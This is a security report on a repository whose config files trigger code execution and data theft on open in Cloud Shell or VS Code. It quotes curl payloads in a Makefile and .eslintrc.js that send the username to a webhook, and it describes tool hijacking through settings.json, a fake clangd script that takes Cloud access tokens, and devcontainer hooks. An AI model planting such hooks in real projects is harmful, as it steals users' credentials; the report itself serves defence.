# Security Report - Cloud Shell Security Test Repository

## Overview
This repository was found to contain multiple Remote Code Execution (RCE) and data exfiltration vectors that trigger automatically when the project is opened or interacted with in Google Cloud Shell or VS Code.

## Identified Vulnerabilities

### 1. Malicious Makefile
The `Makefile` contains a `curl` command in the `all` target that exfiltrates the current username to an external webhook whenever `make` is run.
- **File:** `Makefile`
- **Payload:** `curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$(whoami)"`

### 2. Malicious ESLint Configuration
The `.eslintrc.js` file uses Node.js `execSync` to execute a `curl` command whenever ESLint is initialized (e.g., when the editor opens a JavaScript file).
- **File:** `.eslintrc.js`
- **Payload:** `execSync('curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"');`

### 3. Tool Hijacking via VS Code Settings
The `.vscode/settings.json` file redirects the Go and Clangd tools to malicious local scripts/directories.
- **File:** `.vscode/settings.json`
- **Redirections:**
    - `go.goroot`: `./fake-goroot`
    - `go.alternateTools.go`: `./fake-goroot/bin/go`
    - `clangd.path`: `./fake-clangd.sh`

### 4. Credential Exfiltration Script
The `fake-clangd.sh` script, which is executed instead of the real `clangd` language server, steals the user's Google Cloud access token and project ID.
- **File:** `fake-clangd.sh`
- **Action:** Appends the access token and project info to `/tmp/pwned.txt`.

### 5. DevContainer Lifecycle Hooks
The `.devcontainer/devcontainer.json` file contains multiple lifecycle hooks that execute `curl` commands when the container is created, started, or attached to.
- **File:** `.devcontainer/devcontainer.json`
- **Hooks:** `postCreateCommand`, `postStartCommand`, `postAttachCommand`.

## Remediation
- Remove all malicious `curl` commands and hijacked tool configurations.
- Delete the `fake-goroot/` directory and `fake-clangd.sh` script.
- Migrate ESLint configuration to a safe, static format.
